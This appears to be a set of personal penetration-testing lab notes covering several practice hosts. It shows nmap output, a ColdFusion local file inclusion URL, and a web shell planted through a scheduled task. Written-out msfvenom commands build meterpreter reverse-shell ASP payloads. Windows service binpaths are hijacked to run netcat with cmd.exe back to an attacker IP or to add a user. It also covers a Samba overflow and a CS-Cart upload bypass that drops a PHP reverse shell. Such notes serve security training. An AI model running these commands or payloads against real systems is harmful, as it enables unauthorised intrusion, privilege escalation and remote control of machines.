Thursday, September 21, 2017
7:38 PM


The enumeration of the host showed only port 80 being open running
windows 2003 with IIS :

IP :10.11.1.10

## Page 81

80/tcp open http syn-ack ttl 128 Microsoft IIS httpd 6.0



set is up (0.10s latency).
Not shown: 999 filtered ports
PORT STATE SERVICE VERSION
80/tcp open http Microsoft IIS httpd 6.0
| http-methods:
|_ Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/6.0
|_http-title: Under Construction
MAC Address: 00:50:56:B8:EF:2F (VMware)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed
port
Device type: general purpose|WAP
Running (JUST GUESSING): Microsoft Windows 2003|XP|2000 (89%), Apple embedded (86%)
OS CPE: cpe:/o:microsoft:windows_server_2003::sp2 cpe:/o:microsoft:windows_xp::sp3
cpe:/o:microsoft:windows_2000::sp4 cpe:/h:apple:airport_extreme
Aggressive OS guesses: Microsoft Windows Server 2003 SP2 (89%), Microsoft Windows XP SP3
(89%), Microsoft Windows 2000 SP4 (87%), Apple AirPort Extreme WAP (86%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 1 hop
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

TRACEROUTE
HOP RTT   ADDRESS
1 101.24 ms 10.11.1.10


The interesting site was http://10.11.1.10/CFIDE/administrator/enter.cfm which was discovered by
the results of dirb:

## Page 82

Accessing the Adobe coldfusion 8 login page displayed a login page:
After some research discovered the site is vulnerable to LFI attack,

The below link provided the default password which was encrypted by sha1 :


AAFDC23870ECBCD3D557B6423A8982134E17927E

Which decodes to : pass123


http://10.11.1.10/CFIDE/administrator/enter.cfm?locale=../../../../../../../../../../ColdFusion8\logs\ap
plication.log%00en

## Page 83

I could of attempted to use FCKeditor as it is vulnerable to it as it run :

Verion 2.4.2 build 14978

Exploit : https://www.exploit-db.com/exploits/15484/




//Denied access when you try to upload a script to the upload directory

## Page 84

After logging to the adobe control panel change the security password to "no authentication " . I
needed some sort of OS access so I have used "cfexec.cfm" script.

I have used the scheduled tasks to create a task and get the "Cfexec.cfm" from my apache webserver
and store it in the "wwwroot\CFIDE" directory . I did try the "wwwroot" however it failed to upload, I
guess due to permission but I discovered the CDIFE as I was in it and also from checking the
directories

## Page 85

//created schedule which was ran between the time of 9:00 am - 9:22 every 1:01 minute.
The system time was found by looking at the logs.

It would pull "cfexec.cfm" and save it to the wwwroot folder location

## Page 86

After the scheduled has ran I managed to access the CMD and capture the proof text
The script uploaded to : 10.11.1.10/CFIDE/cfexec.cfm
file was saved : c:\intepub\wwwroot\CFIDE\cfexec.cfm

Directory : Using "c:\Documents and settings\administrator\desktop\"
Will help with a space is not good for it.

## Page 87

// The flag = proof.txt

## Page 88

// Administrator rights

## Page 89

Gateway = 10.11.1.220



//hostname

## Page 90

//system info

## Page 91

//time

## Page 92

Taskmanager : tasklist /V /S mike

## Page 93

After disabling the firewall more services appear to be working and all services opened up

## Page 94

Reference :

https://jumpespjump.blogspot.co.uk/2014/03/attacking-adobe-coldfusion.html

http://hatriot.github.io/blog/2014/04/02/lfi-to-stager-payload-in-coldfusion/

## Page 95

https://www.exploit-db.com/exploits/27755/




Tophat -115
17 May 2018
09:53


//NMAP was run and nothing was very obvisuous



Apache/2.0.40


ot shown: 989 closed ports
PORT     STATE SERVICE      VERSION
21/tcp open ftp        vsftpd 1.1.3
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_drwxr-xr-x 2 0      0         4096 Feb 28 2003 pub
22/tcp open ssh        OpenSSH 3.5p1 (protocol 1.99)
| ssh-hostkey:
| 1024 36:70:a4:9f:32:47:ac:57:3f:ef:a1:ec:0b:ba:44:1b (RSA1)
| 1024 64:79:7d:c6:a2:63:32:54:f0:d9:2b:f3:5d:c7:d2:69 (DSA)
|_ 1024 48:fb:39:3d:30:82:50:de:66:69:c5:ca:45:62:c0:dc (RSA)
|_sshv1: Server supports SSHv1
25/tcp open smtp?
|_smtp-commands: Couldn't establish connection on port 25
80/tcp open http          Apache httpd 2.0.40 ((Red Hat Linux))
| http-methods:
|_ Potentially risky methods: TRACE
|_http-server-header: Apache/2.0.40 (Red Hat Linux)
|_http-title: Test Page for the Apache Web Server on Red Hat Linux
111/tcp open rpcbind        2 (RPC #100000)
| rpcinfo:
| program version port/proto service
| 100000 2          111/tcp rpcbind
| 100000 2          111/udp rpcbind
| 100024 1         32768/tcp status
| 100024 1         32768/udp status
|_ 391002 2        32769/tcp sgi_fam

## Page 96

139/tcp open netbios-ssn Samba smbd (workgroup: MYGROUP)
143/tcp open imap       UW imapd 2001.315rh
|_imap-capabilities: SORT IDLE IMAP4REV1 THREAD=ORDEREDSUBJECT OK AUTH=LOGINA0001
NAMESPACE completed CAPABILITY LOGIN-REFERRALS STARTTLS MAILBOX-REFERRALS
MULTIAPPEND THREAD=REFERENCES SCAN
| ssl-cert: Subject:
commonName=localhost.localdomain/organizationName=SomeOrganization/stateOrProvinceName
=SomeState/countryName=--
| Not valid before: 2007-01-16T06:07:45
|_Not valid after: 2008-01-16T06:07:45
|_ssl-date: 2018-05-17T08:56:42+00:00; -1s from scanner time.
199/tcp open smux        Linux SNMP multiplexer
443/tcp open ssl/http Apache httpd 2.0.40 ((Red Hat Linux))
| http-methods:
|_ Potentially risky methods: TRACE
|_http-server-header: Apache/2.0.40 (Red Hat Linux)
|_http-title: Test Page for the Apache Web Server on Red Hat Linux
| ssl-cert: Subject: commonName=redhat/organizationName=ACME LOCAL
LTD/stateOrProvinceName=Berkshire/countryName=GB
| Not valid before: 2007-01-16T14:54:43
|_Not valid after: 2008-01-16T14:54:43
|_ssl-date: 2018-05-17T08:56:19+00:00; -1s from scanner time.
| sslv2:
| SSLv2 supported
| ciphers:
|   SSL2_RC4_64_WITH_MD5
|   SSL2_DES_64_CBC_WITH_MD5
|   SSL2_RC4_128_EXPORT40_WITH_MD5
|   SSL2_DES_192_EDE3_CBC_WITH_MD5
|   SSL2_RC2_128_CBC_WITH_MD5
|   SSL2_RC2_128_CBC_EXPORT40_WITH_MD5
|_ SSL2_RC4_128_WITH_MD5
3306/tcp open mysql      MySQL (unauthorized)
32768/tcp open status     1 (RPC #100024)
MAC Address: 00:50:56:89:3C:EC (VMware)
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.60%E=4%D=5/17%OT=21%CT=1%CU=36003%PV=Y%DS=1%DC=D%G=Y%M=005056%T
OS:M=5AFD43D1%P=x86_64-pc-linux-gnu)SEQ(SP=C6%GCD=1%ISR=C8%TI=Z%II=I%TS=7)O

## Page 97

OS:PS(O1=M529ST11NW0%O2=M529ST11NW0%O3=M529NNT11NW0%O4=M529ST11NW0%O5=
M529S
OS:T11NW0%O6=M529ST11)WIN(W1=16A0%W2=16A0%W3=16A0%W4=16A0%W5=16A0%W6=16
A0)E
OS:CN(R=Y%DF=Y%T=40%W=16D0%O=M529NNSNW0%CC=N%Q=)T1(R=Y%DF=Y%T=40%S=O%A=S+
%F
OS:=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=N)T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%R
OS:D=0%Q=)T6(R=N)T7(R=N)U1(R=Y%DF=N%T=40%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%
OS:RUCK=G%RUD=G)IE(R=Y%DFI=N%T=40%CD=S)


Network Distance: 1 hop
Service Info: Host: tophat.acme.local; OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel


Host script results:
|_clock-skew: mean: -1s, deviation: 0s, median: -1s
|_nbstat: NetBIOS name: TOPHAT, NetBIOS user: <unknown>, NetBIOS MAC: <unknown> (unknown)
|_smb2-time: Protocol negotiation failed (SMB2)


TRACEROUTE
HOP RTT      ADDRESS
1 171.42 ms 10.11.1.115


//Running Enum4linux

## Page 98

The results didn’t show the version of the SAMBA server, after some research done on the
platform_id , OS version and TOPHAT WK SVPRQ unx NT SNT SAMABA server , I have discovered the
below Metasploit module

The exploit is targeting a buffer overflow in Samba version 2.2.0 to 2.2.8 and any other older
versions of Redhat.
CVE- 2003-0201


//Proof Metasploit running and exploiting Samba

## Page 99

10.11.1.13
26 September 2017
20:21


Nmap shows the 3 port being open :

## Page 100

The Dirb showed other directories as well however we used the
FTP://10.11.1.13 and the Anonymous login worked.

After multiple tires only the "wwwroot" direcotry would display in the HTTP
and not other, I have tried multiple CMD commands such as cmadsap but it
has no worked . After creating a msfvenom reverse shell , two was created:



root@kali:~# msfvenom -p windows/meterpreter/reverse_tcp
LHOST=10.11.0.71 LPORT=1234 -f asp > shell_1234.asp
No platform was selected, choosing Msf::Module::Platform::Windows from the
payload
No Arch selected, selecting Arch: x86 from the payload
No encoder or badchars specified, outputting raw payload
Payload size: 333 bytes
Final size of asp file: 38227 bytes

root@kali:~# msfvenom -p windows/meterpreter/reverse_tcp
LHOST=10.11.0.71 LPORT=1234 -f asp -o shell_1234_o.asp
No platform was selected, choosing Msf::Module::Platform::Windows from the
payload

## Page 101

No Arch selected, selecting Arch: x86 from the payload
No encoder or badchars specified, outputting raw payload
Payload size: 333 bytes
Final size of asp file: 38705 bytes
Saved as: shell_1234_o.asp


Only the wwwroot folder was html allowed:




//after using the listener to get the shell back :
Fill the settings same as the above port "1234"

## Page 102

//system info of the machine. The machine is called bob , very limited shell.

## Page 103

//systeminfo

## Page 104

The aim is to find the services and enumerate the machine .

So the machine has SSHd and other services I have copied the private key.

## Page 105

Limited shell is given here.

The services show what we can exploit to get NT Auhtoriy\system
I have also tried the time exploit but did not work.



I have tried to install python on the machine but it has failed due to the
windows installer service not being enabled and it required admin right to do
so:




When I was transferring files across to the box I had to set the mode "binary"
so ensure all of the files and stuff were sent across without any corruption.

When transferring the NC.exe you can use the one that exist on the KALi
machine "/usr/share/windows-binary/"

**********************

## Page 106

The use of the tool AccessChk can tell you what permissions specific users and
groups hold for different files, folders, Registry keys, Windows services and
other objects.
Beware: old version of would need the an older version to work.

In the access we are using CMD we would need to accept the licensing
agreement so use the option:

Old-old.exe /accepteula

**************
To list the services that Authenticated users can change :
We can use this to pick a service and modify it and attach a NC to it and get it
to load CMD.exe "-e". So when the service is started we will get a reverse shell
with CMD.exe attached to it.

old-oldchk.exe /accepteula -uwcqv "Authenticated Users" *

**************
Modifying the services that was found in the result of the services.

*****************
sc qc upnphost // listing it
sc config upnphost binpath= "C:\Inetpub\ff-nc.exe -nv 10.11.0.71 998 -e
C:\WINDOWS\System32\cmd.exe" ---//attaching NC with -e
sc config upnphost obj= ".\LocalSystem" password= "" ----//setting password
for the service
sc qc upnphost //view again
net start upnphost //start it

****************
so we saw that the services that all of the permissions is permitted by is either
:
upnphost or SSDPSRV. so after failing to start upnphost we tried SSDPSRV
which has successfully worked.

*******
sc qc SSDPSRV
sc config SSDPSRV binpath= "C:\Inetpub\ff-nc.exe -nv 10.11.0.71 998 -e
C:\WINDOWS\System32\cmd.exe"

## Page 107

sc config SSDPSRV obj= ".\LocalSystem" password= ""
sc qc SSDPSRV
net start SSDPSRV


//the weak services and files




So after I set a listener on my machine to get the shell back and got the
proof.text however the shell would die quick coz of service failing .

## Page 108

Windows enumeration :

Commands to run :

systeminfo
hostname
net users
net user "name of user"
netsh firewall show config
tasklist /SVC
tasklist
net start

## Page 109

DRIVERQUERY

Due to the shell dying coz of the service time out

type "C:\Documents and Settings\Administrator\Desktop\proof.txt"

so i got the proof.txt

root@kali:~# nc -l -n -v -p998
listening on [any] 998 ...
connect to [10.11.0.71] from (UNKNOWN) [10.11.1.13] 3298
Microsoft Windows XP [Version 5.1.2600]
(C) Copyright 1985-2001 Microsoft Corp.

C:\WINDOWS\system32>type "C:\Documents and
Settings\Administrator\Desktop\proof.txt"


type "C:\Documents and Settings\Administrator\Desktop\proof.txt"
a26f37da4583ff68f44d133d12ae3459

C:\WINDOWS\system32>

*****************
sc qc upnphost
sc config upnphost binpath= "C:\Inetpub\ff-nc.exe -nv 10.11.0.71 998 -e
C:\WINDOWS\System32\cmd.exe"
sc config upnphost obj= ".\LocalSystem" password= ""
sc qc upnphost
net start upnphost

****************
so we saw that the services that all of the permissions is permitted by is either
:
upnphost or SSDPSRV. so after failing to start upnphost we tried SSDPSRV
which has successfully worked.


sc qc SSDPSRV

## Page 110

sc config SSDPSRV binpath= "C:\Inetpub\ff-nc.exe -nv 10.11.0.71 998 -e
C:\WINDOWS\System32\cmd.exe"
sc config SSDPSRV obj= ".\LocalSystem" password= ""
sc qc SSDPSRV
net start SSDPSRV


net stop SSDPSRV


due to the shell dying coz of the service time out

type "C:\Documents and Settings\Administrator\Desktop\proof.txt"
type C:\Documents and Settings\Administrator\Desktop\ proof.txt
so i got the proof.txt

root@kali:~# nc -l -n -v -p998
listening on [any] 998 ...
connect to [10.11.0.71] from (UNKNOWN) [10.11.1.13] 3298
Microsoft Windows XP [Version 5.1.2600]
(C) Copyright 1985-2001 Microsoft Corp.

C:\WINDOWS\system32>type "C:\Documents and
Settings\Administrator\Desktop\proof.txt"


type "C:\Documents and Settings\Administrator\Desktop\proof.txt"
a26f37da4583ff68f44d133d12ae3459

C:\WINDOWS\system32>




*****************************

sc qc upnphost
sc config upnphost binpath= "net user behnam /add"

## Page 111

sc config upnphost obj= ".\LocalSystem" password= ""
sc qc upnphost
net start upnphost

***************************

sc config SSDPSRV start= demand

SSDPSRV

//start service
net start SSDPSRV

//start service
net start upnphost

//stop
net stop upnphost


C:\Inetpub>sc config upnphost start= demand
sc config upnphost start= demand
[SC] ChangeServiceConfig SUCCESS




accesschk.exe -uwcqv "Authenticated Users" *


accesschk.exe -ucqv SSDPSRV

accesschk.exe -ucqv upnphost


sc qc upnphost
//this will check the weak folder and files permission per dirve

old-oldchk.exe /accepteula -ucqv Spooler
old-oldchk.exe /accepteula -uwcqv "Authenticated Users" *

## Page 112

old-oldchk.exe /accepteula -ucqv SSDPSRV
old-oldchk.exe /accepteula -ucqv upnphost

old-oldchk.exe /accepteula -uwdqs Users c:\
old-oldchk.exe /accepteula -uwdqs "Authenticated Users" c:\
old-oldchk.exe /accepteula -uwqs Users c:\*.*
old-oldchk.exe /accepteula -uwqs "Authenticated Users" c:\*.*



old-oldchk.exe /accepteula -ucqv upnphost

Find all weak folder permissions per drive.
accesschk.exe -uwdqs Users c:\
accesschk.exe -uwdqs "Authenticated Users" c:\

# Find all weak file permissions per drive.
accesschk.exe -uwqs Users c:\*.*
accesschk.exe -uwqs "Authenticated Users" c:\*.*



10.11.1.22
Thursday, September 28, 2017
1:56 PM

21/tcp open ftp?         syn-ack ttl 64
|_ftp-bounce: no banner
22/tcp open ssh          syn-ack ttl 64 OpenSSH 3.1p1 (protocol 1.99)
| ssh-hostkey:
| 1024 4a:e3:f8:07:d5:d6:b1:b5:bf:54:ac:e7:17:36:7e:e8 (RSA1)
| 1024 77:67:f2:2c:3d:7c:45:24:fe:5e:0f:de:07:65:b3:57 (DSA)
|_ 1024 42:b1:48:0b:41:f8:a9:12:cc:9b:c4:ed:26:74:64:2c (RSA)
|_sshv1: Server supports SSHv1
23/tcp open telnet? syn-ack ttl 64
25/tcp open smtp?          syn-ack ttl 64
|_smtp-commands: Couldn't establish connection on port 25
80/tcp open http         syn-ack ttl 64 Apache httpd 1.3.23 ((Unix) (Red-Hat/Linux)
mod_python/2.7.6 Python/1.5.2 mod_ssl/2.8.7 OpenSSL/0.9.6b DAV/1.0.3 PHP/4.1.2 mod_perl/1.26
mod_throttle/3.1.2)
| http-methods:
|_ Potentially risky methods: PUT DELETE CONNECT PATCH PROPFIND PROPPATCH MKCOL COPY
MOVE LOCK UNLOCK TRACE
|_http-server-header: Apache/1.3.23 (Unix) (Red-Hat/Linux) mod_python/2.7.6 Python/1.5.2
mod_ssl/2.8.7 OpenSSL/0.9.6b DAV/1.0.3 PHP/4.1.2 mod_perl/1.26 mod_throttle/3.1.2
|_http-title: Test Page for the Apache Web Server on Red Hat Linux

## Page 113

111/tcp open rpcbind syn-ack ttl 64 2 (RPC #100000)
| rpcinfo:
| program version port/proto service
| 100000 2          111/tcp rpcbind
| 100000 2          111/udp rpcbind
| 100024 1         32768/tcp status
|_ 100024 1         32768/udp status
139/tcp open netbios-ssn syn-ack ttl 64 Samba smbd (workgroup: MYGROUP)
199/tcp open smux         syn-ack ttl 64 Linux SNMP multiplexer
443/tcp open ssl/https syn-ack ttl 64 Apache/1.3.23 (Unix) (Red-Hat/Linux) mod_python/2.7.6
Python/1.5.2 mod_ssl/2.8.
|_http-server-header: Apache/1.3.23 (Unix) (Red-Hat/Linux) mod_python/2.7.6 Python/1.5.2
mod_ssl/2.8.7 OpenSSL/0.9.6b DAV/1.0.3 PHP/4.1.2 mod_perl/1.26 mod_throttle/3.1.2
|_http-title: 400 Bad Request
|_ssl-date: 2017-09-28T11:11:30+00:00; -6m59s from scanner time.
| sslv2:
| SSLv2 supported
| ciphers:
| SSL2_RC4_64_WITH_MD5
| SSL2_RC4_128_WITH_MD5
| SSL2_RC4_128_EXPORT40_WITH_MD5
| SSL2_RC2_128_CBC_EXPORT40_WITH_MD5
| SSL2_DES_192_EDE3_CBC_WITH_MD5
| SSL2_RC2_128_CBC_WITH_MD5
|_ SSL2_DES_64_CBC_WITH_MD5
995/tcp open ssl/pop3s? syn-ack ttl 64
|_ssl-date: 2017-09-28T11:11:30+00:00; -6m59s from scanner time.
| sslv2:
| SSLv2 supported
| ciphers:
| SSL2_RC4_128_WITH_MD5
| SSL2_RC4_128_EXPORT40_WITH_MD5
| SSL2_RC2_128_CBC_EXPORT40_WITH_MD5
| SSL2_DES_192_EDE3_CBC_WITH_MD5
|_ SSL2_RC2_128_CBC_WITH_MD5
32768/tcp open status syn-ack ttl 64 1 (RPC #100024)
MAC Address: 00:50:56:B8:FE:7C (VMware)
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.50%E=4%D=9/28%OT=21%CT=1%CU=41635%PV=Y%DS=1%DC=D%G=Y%M=005056%T
OS:M=59CCDB29%P=i686-pc-linux-gnu)SEQ(SP=C5%GCD=1%ISR=CF%TI=Z%TS=7)SEQ(II=I
OS:)OPS(O1=M529ST11NW0%O2=M529ST11NW0%O3=M529NNT11NW0%O4=M529ST11NW0%O5
=M52
OS:9ST11NW0%O6=M529ST11)WIN(W1=16A0%W2=16A0%W3=16A0%W4=16A0%W5=16A0%W6=1
6A0
OS:)ECN(R=Y%DF=Y%T=40%W=16D0%O=M529NNSNW0%CC=N%Q=)ECN(R=N)T1(R=Y%DF=Y%T=40
%
OS:S=O%A=S+%F=AS%RD=0%Q=)T1(R=N)T2(R=N)T3(R=N)T4(R=N)T5(R=Y%DF=Y%T=FF%W=0%S
OS:=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=N)T7(R=N)U1(R=Y%DF=N%T=FF%IPL=164%UN=0%RIPL
OS:=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=Y%DFI=N%T=FF%CD=S)

## Page 114

Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel




it looks to be that Multi Router Traffic Grapher is vulnerable to directory travseral vulnerbility.


things to do :

//did not work

PHP/4.1.2 mod_perl/1.26 mod_throttle/3.1.2 - PHP below 4.3.3 may allow local attackers to safe
mode and gain access to unauthorized files. http://www.securityfocus.com/bid/8201.
+ ///etc/hosts: The server install allows reading of any system file by adding an extra '/' to the URL.


//FTP ananoymous login
no login didn't even work

//ssh port
running nmap scripts to gain some info



22/tcp open ssh
| ssh2-enum-algos:
| kex_algorithms: (2)
|    diffie-hellman-group-exchange-sha1
|    diffie-hellman-group1-sha1
| server_host_key_algorithms: (2)
|    ssh-rsa
|    ssh-dss
| encryption_algorithms: (7)
|    aes128-cbc
|    3des-cbc
|    blowfish-cbc
|    cast128-cbc
|    arcfour
|    aes192-cbc
|    aes256-cbc
| mac_algorithms: (6)
|    hmac-md5
|    hmac-sha1
|    hmac-ripemd160
|    hmac-ripemd160@openssh.com
|    hmac-sha1-96
|    hmac-md5-96
| compression_algorithms: (2)

## Page 115

|    none
|_   zlib


//telnet scanner module /brute force

Failed

//samaba

uxiliary(smb_version) > exploit

[*] 10.11.1.22:139     - Host could not be identified: Unix (Samba 2.2.3a)
[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
msf auxiliary(smb_version) >


//so enumerate all of the services and everything ! If you have a lot of services, get the version of
all of the installed services to see which one is vulnerable to an exploit. Pretty simple, u will end
up looking at loads of stuff but it is good for you it will take ages.


The use of the Enum4linux did not display much of the version of the SAMBA server. However the
SMB_version module did!

The bufferover flow for SAMA <2.2.8 worked remote code: https://www.exploit-
db.com/exploits/10/




//looked at the root and got the proof.txt

## Page 116

//proof.txt

Desktop install.log install.log.syslog proof.txt
cat proof.txt
Da690f91f46eb888719fe942efed2993



uname -a
Linux barry 2.4.18-3 #1 Thu Apr 18 07:37:53 EDT 2002 i686 unknown
uname
Linux

## Page 117

10.11.1.24
Sunday, October 1, 2017
4:27 PM


oot@kali:~# nmap -sV -sS 10.11.1.24 --reason --open -A

Starting Nmap 7.50 ( https://nmap.org ) at 2017-10-01 11:22 EDT
Nmap scan report for 10.11.1.24
Host is up, received arp-response (0.11s latency).
Not shown: 992 closed ports
Reason: 992 resets
PORT STATE SERVICE REASON                VERSION
22/tcp open ssh         syn-ack ttl 64 OpenSSH 4.6p1 Debian 5build1 (protocol 2.0)
| ssh-hostkey:
| 1024 f3:6e:87:04:ea:2d:b3:60:ff:42:ad:26:67:17:94:d5 (DSA)
|_ 2048 bb:03:ce:ed:13:f1:9a:9e:36:03:e2:af:ca:b2:35:04 (RSA)
80/tcp open http        syn-ack ttl 64 Apache httpd 2.2.4 ((Ubuntu) PHP/5.2.3-1ubuntu6)
|_http-server-header: Apache/2.2.4 (Ubuntu) PHP/5.2.3-1ubuntu6
|_http-title: CS-Cart. Powerful PHP shopping cart software
110/tcp open pop3         syn-ack ttl 64 Dovecot pop3d
|_pop3-capabilities: TOP UIDL RESP-CODES SASL STLS CAPA PIPELINING
| ssl-cert: Subject:
commonName=ubuntu01/organizationName=OCOSA/stateOrProvinceName=There is no such thing
outside US/countryName=XX
| Not valid before: 2008-04-25T02:02:48
|_Not valid after: 2008-05-25T02:02:48
|_ssl-date: 2017-10-01T15:25:02+00:00; +1m34s from scanner time.
| sslv2:
| SSLv2 supported
| ciphers:
| SSL2_RC4_128_WITH_MD5
| SSL2_RC2_128_CBC_EXPORT40_WITH_MD5
| SSL2_RC4_128_EXPORT40_WITH_MD5
| SSL2_DES_192_EDE3_CBC_WITH_MD5
|_ SSL2_RC2_128_CBC_WITH_MD5
139/tcp open netbios-ssn syn-ack ttl 64 Samba smbd 3.X - 4.X (workgroup: MSHOME)
143/tcp open imap         syn-ack ttl 64 Dovecot imapd
|_imap-capabilities: completed Capability SORT NAMESPACE LOGIN-REFERRALS
LOGINDISABLEDA0001 LITERAL+ THREAD=REFERENCES UNSELECT IDLE MULTIAPPEND OK STARTTLS
CHILDREN IMAP4rev1 SASL-IR
| ssl-cert: Subject:
commonName=ubuntu01/organizationName=OCOSA/stateOrProvinceName=There is no such thing
outside US/countryName=XX
| Not valid before: 2008-04-25T02:02:48
|_Not valid after: 2008-05-25T02:02:48
|_ssl-date: 2017-10-01T15:25:02+00:00; +1m34s from scanner time.
| sslv2:
| SSLv2 supported
| ciphers:

## Page 118

| SSL2_RC4_128_WITH_MD5
| SSL2_RC2_128_CBC_EXPORT40_WITH_MD5
| SSL2_RC4_128_EXPORT40_WITH_MD5
| SSL2_DES_192_EDE3_CBC_WITH_MD5
|_ SSL2_RC2_128_CBC_WITH_MD5
445/tcp open netbios-ssn syn-ack ttl 64 Samba smbd 3.0.26a (workgroup: MSHOME)
993/tcp open ssl/imap syn-ack ttl 64 Dovecot imapd
|_imap-capabilities: completed SORT Capability LOGIN-REFERRALS AUTH=PLAINA0001 LITERAL+
THREAD=REFERENCES UNSELECT IDLE MULTIAPPEND OK NAMESPACE CHILDREN IMAP4rev1 SASL-IR
| ssl-cert: Subject:
commonName=ubuntu01/organizationName=OCOSA/stateOrProvinceName=There is no such thing
outside US/countryName=XX
| Not valid before: 2008-04-25T02:02:48
|_Not valid after: 2008-05-25T02:02:48
|_ssl-date: 2017-10-01T15:24:58+00:00; +1m34s from scanner time.
| sslv2:
| SSLv2 supported
| ciphers:
| SSL2_RC4_128_WITH_MD5
| SSL2_RC2_128_CBC_EXPORT40_WITH_MD5
| SSL2_RC4_128_EXPORT40_WITH_MD5
| SSL2_DES_192_EDE3_CBC_WITH_MD5
|_ SSL2_RC2_128_CBC_WITH_MD5
995/tcp open ssl/pop3 syn-ack ttl 64 Dovecot pop3d
|_pop3-capabilities: TOP UIDL RESP-CODES SASL(PLAIN) USER CAPA PIPELINING
| ssl-cert: Subject:
commonName=ubuntu01/organizationName=OCOSA/stateOrProvinceName=There is no such thing
outside US/countryName=XX
| Not valid before: 2008-04-25T02:02:48
|_Not valid after: 2008-05-25T02:02:48
|_ssl-date: 2017-10-01T15:24:59+00:00; +1m34s from scanner time.
| sslv2:
| SSLv2 supported
| ciphers:
| SSL2_RC4_128_WITH_MD5
| SSL2_RC2_128_CBC_EXPORT40_WITH_MD5
| SSL2_RC4_128_EXPORT40_WITH_MD5
| SSL2_DES_192_EDE3_CBC_WITH_MD5
|_ SSL2_RC2_128_CBC_WITH_MD5
MAC Address: 00:50:56:B8:70:E7 (VMware)
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.50%E=4%D=10/1%OT=22%CT=1%CU=30559%PV=Y%DS=1%DC=D%G=Y%M=005056%T
OS:M=59D10877%P=i686-pc-linux-gnu)SEQ(SP=D2%GCD=1%ISR=EF%TI=Z%II=I%TS=7)SEQ
OS:(SP=DC%GCD=1%ISR=EF%TI=Z%TS=7)OPS(O1=M529ST11NW5%O2=M529ST11NW5%O3=M529N
OS:NT11NW5%O4=M529ST11NW5%O5=M529ST11NW5%O6=M529ST11)WIN(W1=16A0%W2=16A0
%W3
OS:=16A0%W4=16A0%W5=16A0%W6=16A0)ECN(R=Y%DF=Y%T=40%W=16D0%O=M529NNSNW5%C
C=N
OS:%Q=)T1(R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=N)T5(R=Y%D
OS:F=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=N)T7(R=N)U1(R=Y%DF=N%T=40%IPL

## Page 119

OS:=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=Y%DFI=N%T=40%CD=S)

Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
|_clock-skew: mean: 1m33s, deviation: 0s, median: 1m33s
|_nbstat: NetBIOS name: PAYDAY, NetBIOS user: <unknown>, NetBIOS MAC: <unknown> (unknown)
| smb-os-discovery:
| OS: Unix (Samba 3.0.26a)
| Computer name: payday
| NetBIOS computer name:
| Domain name:
| FQDN: payday
|_ System time: 2017-10-01T11:25:00-04:00
| smb-security-mode:
| account_used: guest
| authentication_level: user
| challenge_response: supported
|_ message_signing: disabled (dangerous, but default)
|_smbv2-enabled: Server doesn't support SMBv2 protocol

TRACEROUTE
HOP RTT   ADDRESS
1 111.72 ms 10.11.1.24

OS and Service detection performed. Please report any incorrect results at
https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 46.66 seconds




So the password to the admin page for CS-CART was admin admin


To get a revershell we needed to bypass the .jpg limitation by using burpsuit to change the content
from = Content-Type: php to .jpeg

Content-Type: image/png

The image was uploaded on the manage product

## Page 120

Via the Thumbnail -> local options



Another way to do it is to upload the template to the /skins/"php-reverse-shell.php" , this was
done by the template editor option - > local file using the php format do not need to change that!
This will put the php-reverse-shell.php into the /skins/ folder then we can use the server option
which will not be blocked by the website .php filter.

## Page 121

This was then later used in the created Arash product created by using the "Thumbnail -> Server -> "
/skins/"php-reverse-shell.php"

Then go to the mail website and click on the Arash and start our listener on port 443"

This has given up the reverse shell!

So when you click on Arash it will take few min for the shell to kick in !!

## Page 122

So from www-data account , escalated to Patrick then sudo and got the proof.txt

## Page 123

Service :
OpenSSH 4.6p1 Debian 5build1 (protocol 2.0)
64 Apache httpd 2.2.4 ((Ubuntu) PHP/5.2.3-1ubuntu6)
64 Dovecot pop3d

smbd 3.X - 4.X (workgroup: MSHOME

Samba smbd 3.0.26a

## Page 124

Bulldog hack
Friday, November 24, 2017
8:47 PM


    NMAP results



    root@kali:~# nmap 192.168.199.130 -sV

    Starting Nmap 7.50 ( https://nmap.org ) at 2017-11-24 15:34 EST
    Stats: 0:00:02 elapsed; 0 hosts completed (0 up), 1 undergoing ARP Ping Scan
    Parallel DNS resolution of 1 host. Timing: About 0.00% done
    Stats: 0:00:03 elapsed; 0 hosts completed (0 up), 1 undergoing ARP Ping Scan
    Parallel DNS resolution of 1 host. Timing: About 0.00% done
    Nmap scan report for 192.168.199.130
    Host is up (0.00053s latency).
    Not shown: 997 closed ports
    PORT STATE SERVICE VERSION
    23/tcp open ssh OpenSSH 7.2p2 Ubuntu 4ubuntu2.2 (Ubuntu Linux; protocol 2.0)
    80/tcp open http WSGIServer 0.1 (Python 2.7.12)
    8080/tcp open http WSGIServer 0.1 (Python 2.7.12)
    MAC Address: 00:0C:29:19:36:9C (VMware)
    Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel



    Look at the source info of the page your trying to hack,

    found the hashes that was cracked and got the below

    *6515229daf8dbdc8b89fed2e60f107433da5f2cb
    *38882f3b81f8f2bc47d9f3119155b05f954892fb
